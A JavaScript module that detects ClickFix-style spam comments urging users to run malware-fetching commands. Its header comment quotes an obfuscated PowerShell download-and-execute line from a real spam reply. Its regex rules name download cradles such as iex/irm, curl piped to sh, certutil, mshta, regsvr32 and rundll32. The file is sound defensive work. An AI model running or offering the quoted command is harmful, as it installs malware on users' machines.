// Spam accounts answer issues with "run this to fix it" commands (ClickFix)
// that download and run malware: #97's was
//   iex (irm ("{0}yslab.{1}bs" -f "s","s"))
// phishingRule names the rule a comment breaks, or returns null.

// Quoted lines are people replying to (or by email to) such a comment.
// Backticks are Markdown's code marks, and PowerShell's escape character
// for obfuscated names like i`e`x.
function clean(body) {
  return (body || "")
    .split(/\r?\n/)
    .filter(line => !/^\s*>/.test(line))
    .join("\n")
    .replace(/[\u200b-\u200d\u2060\ufeff`^]/g, "");
}

const fetch = String.raw`\birm\b|\biwr\b|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|net\.webclient|frombase64string|start-bitstransfer|-f\s*["']`;

const rules = [
  ["ps-iex-fetch", new RegExp(String.raw`\b(iex|invoke-expression)\b\s*[(\[$"'&{.]?[^\n]{0,200}?(${fetch})`, "i")],
  ["ps-fetch-iex", new RegExp(String.raw`(${fetch})[^\n]{0,300}?\|\s*(iex|invoke-expression)\b`, "i")],
  ["ps-fetch-format", /\b(irm|iwr|invoke-webrequest|invoke-restmethod)\s*\(?\s*\(?\s*["'][^"'\n]*\{\d\}[^\n]*-f\s*["']/i],
  ["ps-encoded", /\b(powershell|pwsh)(\.exe)?\b[^\n]{0,200}?\s-(e|ec|en|enc|enco|encodedcommand)\s+["']?[a-z0-9+/=]{24,}/i],
  ["mshta-remote", /\bmshta(\.exe)?\s+["']?(https?:\/\/|vbscript:|javascript:)/i],
  ["curl-pipe-shell", /\b(curl|wget)\b[^\n|]{0,300}?https?:\/\/[^\n|]*\|\s*(sudo\s+)?(sh|bash|zsh|python[0-9.]*|pwsh|powershell)\b/i],
  ["certutil-download", /\bcertutil(\.exe)?\b[^\n]{0,200}?-urlcache\b[^\n]{0,200}?https?:\/\//i],
  ["regsvr32-remote", /\bregsvr32(\.exe)?\b[^\n]{0,200}?\/i:\s*https?:/i],
  ["rundll32-script", /\brundll32(\.exe)?\b[^\n]{0,200}?javascript:/i],
];

function phishingRule(body) {
  const text = clean(body);
  const hit = rules.find(([, re]) => re.test(text));
  return hit ? hit[0] : null;
}

module.exports = { phishingRule };
